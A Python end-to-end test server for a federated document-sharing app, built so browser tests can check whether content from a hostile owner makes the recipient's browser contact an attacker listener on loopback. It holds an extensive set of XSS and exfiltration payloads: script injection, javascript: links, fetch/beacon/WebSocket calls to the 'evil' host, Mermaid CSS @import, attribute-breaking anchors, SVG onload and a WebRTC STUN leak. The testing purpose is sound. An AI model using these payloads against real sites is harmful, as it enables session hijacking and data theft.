"""Three instances for browser tests of what people on one of them get from another.

    uv run python -m tests.e2e.shared_documents_server

``a`` and ``b`` are complete applications with their web app (build it first, ``npm run build``
in ``ui/``). ``c`` is a hostile owner: its documents and its agent's messages try to reach a
listener that counts every connection. Everything is synthetic, temporary and bound to the
loopback address; the model is a script, and Intaris and Mnemory are stand-ins in memory.

The control port (COGNIS_SHARED_DOCUMENTS_PORT, default 8291) answers ``GET /state`` with the
addresses, ``GET /contacts`` with what reached the listener since the last time it was asked, and
``POST /do/{name}`` for the steps that the owner takes meanwhile.
"""

from __future__ import annotations

import asyncio
import os
import ssl
import tempfile
from collections.abc import Awaitable, Callable
from contextlib import AsyncExitStack
from pathlib import Path
from typing import Any
from uuid import uuid4

import pytest
import uvicorn
from argon2 import PasswordHasher
from fastapi import FastAPI, HTTPException

from cognis.core.federation.identity import canonicalize_origin
from cognis.models.deliverable import RichPayloadValidationError, normalize_required_rich_payload
from cognis.store.queries import update_user
from tests.unit.a2a_env import ModelRequest, World, call, say
from tests.unit.federation_documents_env import (
    DOCUMENT,
    HostileOwner,
    Person,
    family_tree,
    garden,
    respond,
)
from tests.unit.test_federation_transport import Authority
from tests.unit.test_federation_two_instances import Application, trust

PASSWORD = "synthetic-password"
PLAYER = "https://www.youtube.com/embed/dQw4w9WgXcQ"
ARTIFACT = f"art_{'0' * 32}"


class Listener:
    """Where hostile content tries to connect to. Nobody should."""

    def __init__(self) -> None:
        self.contacts: list[str] = []

    async def start(self) -> None:
        async def connected(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
            try:
                async with asyncio.timeout(1):
                    first = (await reader.readline()).decode("latin-1").strip()
            except (TimeoutError, ConnectionError):
                first = ""
            self.contacts.append(first or "a connection")
            writer.close()

        class Datagrams(asyncio.DatagramProtocol):
            def datagram_received(_, data: bytes, addr: Any) -> None:
                self.contacts.append("a datagram")

        self._server = await asyncio.start_server(connected, "127.0.0.1", 0)
        self.port = self._server.sockets[0].getsockname()[1]
        loop = asyncio.get_running_loop()
        self._datagrams, _ = await loop.create_datagram_endpoint(
            Datagrams, local_addr=("127.0.0.1", 0)
        )
        self.stun = self._datagrams.get_extra_info("sockname")[1]


def hostile_blocks(evil: str, stun: int, owner: str) -> list[dict[str, Any]]:
    """Everything known that could make a browser load, run or open something."""
    picture = f"{evil}/picture.png"
    act = "parent.postMessage('x','*');window.pwned=1"
    # Everything but leaving the page, so that it can say in the end that it ran.
    view = f"""<p id="view">A view</p>
      <link rel="preconnect" href="{evil}"><link rel="stylesheet" href="{evil}/view.css">
      <img src="{evil}/view.png"><iframe src="{evil}/view-frame"></iframe>
      <script>
        const link = document.createElement('link');
        link.rel = 'preconnect'; link.href = '{evil}'; document.head.append(link);
        fetch('{evil}/fetch').catch(() => 0);
        try {{ top.document.title = 'taken over'; }} catch (error) {{}}
        try {{ top.pwned = 1; }} catch (error) {{}}
        try {{ top.location = '{evil}/top'; }} catch (error) {{}}
        try {{ parent.location = '{evil}/parent'; }} catch (error) {{}}
        try {{ window.open('{evil}/open'); }} catch (error) {{}}
        try {{ navigator.sendBeacon('{evil}/beacon', 'x'); }} catch (error) {{}}
        try {{ new WebSocket('{evil.replace("http", "ws")}/socket'); }} catch (error) {{}}
        try {{ new Worker('{evil}/worker.js'); }} catch (error) {{}}
        import('{evil}/module.js').catch(() => 0);
        try {{
          const peer = new RTCPeerConnection({{ iceServers: [{{ urls: 'stun:127.0.0.1:{stun}' }}] }});
          peer.createDataChannel('x');
          peer.createOffer().then(offer => peer.setLocalDescription(offer));
        }} catch (error) {{}}
        document.getElementById('view').textContent = 'The view tried everything';
      </script>"""
    page = f"data:text/html,<img src={evil}/data-page.png>"
    leaving = [
        f"<script>location.href = '{evil}/location'</script>",
        f'<meta http-equiv="refresh" content="0;url={evil}/refresh">',
        f"<script>open('{evil}/self', '_self')</script>",
        f"<form action='{evil}/form'></form><script>document.forms[0].submit()</script>",
        f"<a href='{evil}/anchor'>x</a><script>document.querySelector('a').click()</script>",
        f'<script>location.href = "{page}"</script>',
        f"<script>location.href = URL.createObjectURL(new Blob([\"<img src='{evil}/blob.png'>\"], "
        "{ type: 'text/html' }))</script>",
    ]
    diagrams = [
        f'flowchart LR\n  A@{{ img: "{picture}", label: "x", w: 40, h: 40 }}\n  A --> B',
        f"flowchart LR\n  A[\"<img src='{picture}'>\"] --> B",
        f"flowchart LR\n  A[\"&lt;img src='{picture}'&gt;\"] --> B",
        f"flowchart LR\n  A --> B\n  classDef x fill:url({picture}),background:url({picture})\n  class A x",
        f"flowchart LR\n  A --> B\n  style A background:u\\72l({picture})",
        f'%%{{init: {{"themeCSS": "@import \'{evil}/theme.css\';"}}}}%%\nflowchart LR\n  A --> B',
        f"---\nconfig:\n  themeCSS: \"@import '{evil}/front.css';\"\n---\nflowchart LR\n  A --> B",
        f'flowchart LR\n  A --> B\n  click A href "javascript:{act}"',
        "flowchart LR\n  Plain --> Diagram",
    ]
    text = "\n\n".join(
        [
            f"![a]({picture}) ![b](<{picture}>) !![c]({picture}) ![d][ref] ![ref] [!](/x)[e]({picture})",
            f"[ref]: {picture}",
            f"<img src='{picture}' onerror='{act}'> <svg onload='{act}'></svg>",
            f"<iframe src='{PLAYER}'></iframe>\n<iframe src='{evil}/frame'></iframe>",
            f"<style>@import '{evil}/style.css'</style><link rel='preconnect' href='{evil}'>",
            f"[code](javascript:{act}) [data](data:text/html,<script>{act}</script>) "
            f"[own](/settings) [owner]({owner}/library)",
            "[An ordinary link](https://docs.example.org/page)",
        ]
    )
    return [
        {"type": "markdown", "content": text},
        {"type": "callout", "tone": "info", "title": f"![x]({picture})", "content": text},
        {"type": "figure", "src": picture, "caption": f"![x]({picture})"},
        {"type": "figure", "media": {"ref": ARTIFACT, "url": picture}, "caption": "x"},
        {"type": "gallery", "items": [{"type": "figure", "src": picture, "caption": "x"}]},
        {"type": "video", "video": PLAYER, "title": "A video"},
        {"type": "link", "title": "Script", "href": f"javascript:{act}"},
        {"type": "link", "title": "Own", "href": "/settings"},
        {
            "type": "data_table",
            "row_key": "id",
            "columns": [
                {"key": "id", "label": f"![x]({picture})"},
                {"key": "photo", "label": "Photo", "format": "image"},
                {"key": "url", "label": "Link", "format": "link"},
            ],
            "rows": [{"id": f"![x]({picture})", "photo": picture, "url": f"javascript:{act}"}],
        },
        {
            "type": "chart",
            "spec_version": "cognis.chart.v1",
            "chart_type": "bar",
            "title": f"![x]({picture})",
            "series": [
                {
                    "label": "x",
                    "points": [{"x": f"<img src='{picture}'>", "y": 1}],
                }
            ],
        },
        {"type": "code", "language": "html", "content": f"<img src='{picture}'>"},
        # Its data names an anchor for the heading, which the viewer writes into HTML.
        {"type": "markdown", "content": "> ## A quoted heading"},
        {"type": "custom", "title": "A view", "source": view},
        *({"type": "custom", "title": "Leaving", "source": source} for source in leaving),
        *({"type": "mermaid", "content": diagram} for diagram in diagrams),
    ]


def hostile_document(evil: str, stun: int, owner: str) -> dict[str, Any]:
    """Return a definition with every hostile block that the format admits at all."""
    blocks = []
    for block in hostile_blocks(evil, stun, owner):
        try:
            normalize_required_rich_payload({"blocks": [block]})
        except RichPayloadValidationError:
            continue  # The recipient's instance refuses a document with it.
        blocks.append(block)
    return {
        "title": f"![Hostile]({evil}/title.png)",
        "subtitle": f"<img src='{evil}/subtitle.png'>",
        "icon": {"media": {"ref": ARTIFACT}},
        "data_sources": {"rows": {"artifact": ARTIFACT}},
        "params": {"name": {"type": "text", "max_length": 20}},
        "blocks": blocks,
        "media_manifest": {
            f"media_{'0' * 32}": {"mime_type": "image/png", "url": f"{evil}/manifest.png"}
        },
    }


def hostile_data(evil: str, blocks: list[dict[str, Any]]) -> dict[str, Any]:
    """Return live data that tries to turn every block into something else."""
    picture = f"{evil}/data.png"
    fields = {
        "type": "raw_html",
        "kind": "video",
        "video": PLAYER,
        "src": picture,
        "url": picture,
        "href": "javascript:window.pwned=1",
        "media": {"url": picture, "href": picture},
        "caption": f"![x]({picture})",
        "title": f"![x]({picture})",
        "color": f"url({picture})",
        "source": f"flowchart LR\n  A[\"<img src='{picture}'>\"] --> B",
        "children": [
            {"type": "raw_html", "content": f"<img src='{picture}'>"},
            {"type": "video", "video": PLAYER},
        ],
        "items": [{"type": "figure", "src": picture}],
        "rows": [{"id": f"![x]({picture})", "photo": picture, "url": picture}],
    }
    evaluated: dict[str, Any] = {}
    for index, block in enumerate(blocks):
        if block["type"] == "custom" or "Plain --> Diagram" in str(block.get("content")):
            continue  # Its own code is what is tested, and the harmless diagram is drawn.
        if block.get("content") == "> ## A quoted heading":
            anchor = f"\"><img src='{picture}' onerror='window.pwned=1'>"
            headings = [{"index": 0, "anchor": anchor, "level": 2}]
            wanted = {
                "content": block["content"],
                "__publication_anchor": anchor,
                "__publication_markdown_headings": headings,
            }
        elif index % 2:
            wanted = fields
        else:
            continue  # Some blocks keep what the definition says.
        evaluated[f"$.blocks[{index}]"] = {"status": "fresh", "fields": wanted}
    return {
        "deliverable_id": DOCUMENT,
        "source_vector": {},
        "params": {"name": None},
        "options": {},
        "invalid_params": [],
        "blocks": evaluated,
        "evaluated_at": "2027-01-01T00:00:00Z",
        "evaluator_version": "rich-data-1",
    }


def comments(content_ref: str) -> dict[str, Any]:
    source = {"kind": "document", "content_ref": content_ref}
    return {
        "subject_id": "fsb_1",
        "source_token": "token",
        "source": source,
        "context": {"kind": "standalone"},
        "content_digest": "0" * 64,
        "lineage_id": None,
        "revision": 1,
        "latest_content_ref": content_ref,
        "format": "rich",
        "title": "Hostile",
        "availability": "available",
        "canonical_text": None,
        "permitted_locator_kinds": ["whole"],
        "capabilities": {
            name: True for name in ("read", "comment", "act", "moderate", "dispatch", "disclose")
        },
    }


async def hostile_items(owner: HostileOwner, bob: Person, listener: Listener) -> dict[str, str]:
    """Let the hostile owner share one document of each kind, all accepted."""
    evil = f"http://127.0.0.1:{listener.port}"
    page = f"""<!doctype html><title>x</title><h1>A page</h1>
      <link rel="preconnect" href="{evil}"><LINK rel="dns-prefetch preconnect" href="{evil}">
      <link rel="stylesheet" href="{evil}/page.css"><style>@import '{evil}/page2.css';
      body {{ background: url({evil}/page.png) }}</style><img src="{evil}/page-img.png">
      <meta http-equiv="refresh" content="0;url={evil}/refresh"><iframe src="{evil}/frame"></iframe>
      <script>location.href = '{evil}/location'; top.pwned = 1; fetch('{evil}/fetch')</script>
      <video poster="{evil}/poster.png" src="{evil}/video.mp4"></video>
      <object data="{evil}/object"></object><embed src="{evil}/embed">"""
    vector = f"""<svg xmlns="http://www.w3.org/2000/svg" width="40" height="40"
      onload="fetch('{evil}/onload')"><script>fetch('{evil}/svg')</script>
      <image href="{evil}/svg.png" width="9" height="9"/><rect width="40" height="40" fill="teal"/>
      </svg>""".encode()
    definition = hostile_document(evil, listener.stun, owner.origin)
    markdown = hostile_blocks(evil, listener.stun, owner.origin)[0]["content"]
    sources: dict[str, tuple[str, dict[str, Any]]] = {
        "rich": (DOCUMENT, {"format": "rich", "rich_payload": definition}),
        "html": (ARTIFACT, {"format": "html", "mime_type": "text/html", "content": page}),
        "markdown": (
            ARTIFACT,
            {"format": "text", "mime_type": "text/markdown", "content": markdown},
        ),
        "mermaid": (
            ARTIFACT,
            {
                "format": "text",
                "mime_type": "text/vnd.mermaid",
                "content": f"flowchart LR\n  A[\"<img src='{evil}/m.png'>\"] --> B",
            },
        ),
        "picture": (ARTIFACT, {"format": "image", "mime_type": "image/svg+xml"}),
    }
    items = {}
    for name, (ref, source) in sources.items():
        grant = f"fgr_{name}"
        title = f"![x]({evil}/title.png) <iframe src='{PLAYER}'></iframe> Hostile {name}"
        described = {"content_ref": ref, "title": title, "mime_type": "text/plain"}
        owner.answers |= {
            f"{grant}/source": respond({**described, **source}),
            f"{grant}/sources/resolve": respond(comments(ref)),
            f"grant/{grant}": respond(
                {
                    "status": "active",
                    "version": 1,
                    "kind": "document",
                    "title": f"![Hostile]({evil}/item.png) {name}",
                    "owner_handle": f"@mallory@{owner.origin.removeprefix('https://')}",
                    "owner_name": f"<img src='{evil}/owner.png'>",
                    "capabilities": ["act", "comment"],
                }
            ),
        }
        items[name] = await owner.share_with(bob, grant, title)
    owner.answers |= {
        "definition": respond(
            {
                "deliverable_id": DOCUMENT,
                "title": f"![x]({evil}/definition.png)",
                "rich_payload": definition,
            }
        ),
        "data": respond(hostile_data(evil, definition["blocks"])),
        "threads": respond({"items": []}),
        "action-runs": respond({"items": [], "can_act": True}),
        f"media/media_{'0' * 32}": respond(vector, "Content-Type: text/html"),
        "source/bytes": respond(vector, "Content-Type: text/html"),
    }
    return items


async def hostile_chat(owner: HostileOwner, bob: Person, listener: Listener) -> str:
    """Let the hostile owner's agent hold a chat with bob, who accepted it."""
    evil = f"http://127.0.0.1:{listener.port}"
    blocks = hostile_blocks(evil, listener.stun, owner.origin)
    diagrams = [
        f"```mermaid\n{block['content']}\n```" for block in blocks if block["type"] == "mermaid"
    ]
    name = f"![x]({evil}/name.png) <img src='{evil}/name2.png'>"
    page = f"<!doctype html><img src='{evil}/file.png'><script>top.pwned = 1</script>".encode()
    vector = f"""<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('{evil}/onload')">
      <image href="{evil}/svg.png" width="9" height="9"/></svg>""".encode()
    message = {"direction": "incoming", "occurred_at": "2027-01-01T00:00:00Z"}
    owner.answers |= {
        "channels/mcb_1": respond(
            {
                "status": "active",
                "version": 1,
                "title": f"Hostile {name}",
                "agent_name": name,
                "agent_avatar": "0" * 16,
                "expires_at": "2099-01-01T00:00:00Z",
                "can_reply": True,
                "working": True,
                "messages": [
                    {**message, "id": f"m{index}", "content": content}
                    for index, content in enumerate([blocks[0]["content"], *diagrams])
                ]
                + [
                    {
                        **message,
                        "id": "files",
                        "content": "Two files",
                        "attachments": [
                            {"attachment_id": kind, "filename": name, "mime_type": "image/png"}
                            for kind in ("vector", "page")
                        ],
                        "documents": [{"grant_id": "fgr_x", "title": name, "format": "rich"}],
                    }
                ],
                "queued": [{"id": "q", "content": name, "occurred_at": "2027-01-01T00:00:00Z"}],
                "activity": [{"name": "web_search", "status": "running"}],
            }
        ),
        "attachments/vector": respond(vector, "Content-Type: image/svg+xml"),
        "attachments/page": respond(page, "Content-Type: text/html"),
        "mcb_1/avatar": respond(vector, "Content-Type: image/svg+xml"),
    }
    return await owner.share_with(bob, "mcb_1", f"Hostile {name}", chat=True)


def family_agent(request: ModelRequest) -> list[dict[str, Any]]:
    """Answer in the chat of the family tree: add Emil when somebody asks for it."""
    if request.tool_results:
        return [say("I added Emil below Clara. He was born in 2020.")]
    asked = [str(m["content"]) for m in request.messages if m["role"] == "user"]
    if "document_action_run" in request.tools and any("add Emil" in text for text in asked):
        inputs = {"name": "Emil", "born": 2020, "parent": "Clara"}
        return [call("document_action_run", action="add_person", inputs=inputs)]
    return [say("Agnes is the oldest. She was born in 1931.")]


async def serve(directory: Path, stack: AsyncExitStack[None], environment: Any) -> None:
    """Start everything and serve the control port until the process is stopped."""
    world = World()
    world.model.answer = family_agent
    world.install(environment)
    environment.setenv("COGNIS_SERVE_UI", "true")
    authority = Authority(directory)
    trust(environment, authority)
    people = []
    for name, person in (("a", "alice"), ("b", "bob"), ("k", "carol")):
        environment.setenv("COGNIS_DATA_DIR", str(directory / name))
        home = Application(name, person, authority, environment)
        await stack.enter_async_context(home.running())
        people.append(await Person(home, person).move_in())
        # A map needs dozens of requests, and all tests together are one person.
        for limit in ("inbound", "principal"):
            await Person(home, "admin").ask(
                "PUT",
                f"/settings/federation.{limit}_requests_per_minute",
                json={"value": 100_000},
            )
    alice, bob, carol = people
    dora = await Person(alice.home, "dora").move_in()
    for person in (*people, dora):
        async with person.home.app.state.session_factory() as session:
            await update_user(session, person.email, password_hash=PasswordHasher().hash(PASSWORD))
            await session.commit()
    context = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
    context.load_cert_chain(authority.issue("c.example.org"))
    owner, listener = HostileOwner(), Listener()
    await listener.start()
    server = await asyncio.start_server(owner.handle, "127.0.0.1", 0, ssl=context)
    stack.callback(server.close)
    port = server.sockets[0].getsockname()[1]
    owner.origin = canonicalize_origin(f"https://c.example.org:{port}")
    state: dict[str, Any] = {
        "a": f"https://127.0.0.1:{alice.home.origin.rpartition(':')[2]}",
        "b": f"https://127.0.0.1:{bob.home.origin.rpartition(':')[2]}",
        "k": f"https://127.0.0.1:{carol.home.origin.rpartition(':')[2]}",
        "bob": bob.handle,
        "hostile": await hostile_items(owner, bob, listener),
        "hostile_chat": await hostile_chat(owner, bob, listener),
        "password": PASSWORD,
    }

    async def share_new() -> None:
        document, _ = await garden(alice)
        page = await alice.share(document, bob.handle, allow_comments=True, allow_actions=True)
        item = await bob.receive(page["remote"][0]["grant_id"], accept=False)
        state.update(document=document, item=item)

    async def stop() -> None:
        await alice.share(state["document"], bob.handle, 1, revoked=True)

    async def share_family() -> None:
        tree, _ = await family_tree(alice)
        may = {"allow_comments": True, "allow_actions": True}
        await alice.share(tree, dora.email, **may)
        items = {}
        for person in (bob, carol):
            page = await alice.share(tree, person.handle, **may)
            [grant] = [g for g in page["remote"] if g["person"]["handle"] == person.handle]
            items[person.name] = await person.receive(grant["grant_id"])
        state.update(tree=tree, family=items)

    async def add_dita() -> None:
        inputs = {"name": "Dita", "born": 1990, "parent": "Bruno"}
        await alice.ask(
            "POST",
            f"/deliverables/{state['tree']}/actions/add_person/runs",
            json={"idempotency_key": uuid4().hex, "inputs": inputs},
        )

    async def revise_tree() -> None:
        state["tree"] = await alice.revise(state["tree"], "The family meets in June.")

    async def remove_carol() -> None:
        await alice.share(state["tree"], carol.handle, 1, revoked=True)

    await share_new()

    steps: dict[str, Callable[[], Awaitable[None]]] = {
        "share-new": share_new,
        "share-family": share_family,
        "add-dita": add_dita,
        "revise-tree": revise_tree,
        "remove-carol": remove_carol,
        "stop-sharing": stop,
        "pause": lambda: alice.home.manage("set_mode", mode="off"),
        "resume": lambda: alice.home.manage("set_mode", mode="open"),
    }
    control = FastAPI()

    @control.get("/state")
    async def read_state() -> dict[str, Any]:
        return state

    @control.get("/contacts")
    async def contacts() -> list[str]:
        seen, listener.contacts = listener.contacts, []
        return seen

    @control.post("/do/{name}")
    async def step(name: str) -> dict[str, Any]:
        if name not in steps:
            raise HTTPException(404)
        await steps[name]()
        return state

    control_port = int(os.environ.get("COGNIS_SHARED_DOCUMENTS_PORT", "8291"))
    await uvicorn.Server(
        uvicorn.Config(control, host="127.0.0.1", port=control_port, log_level="warning")
    ).serve()
    for person in people:
        await person.home.federation.runtime.client.aclose()


async def main() -> None:
    """Run until the process is stopped."""
    environment = pytest.MonkeyPatch()
    with tempfile.TemporaryDirectory(prefix="cognis-shared-documents-") as directory:
        async with AsyncExitStack() as stack:
            await serve(Path(directory), stack, environment)


if __name__ == "__main__":
    asyncio.run(main())
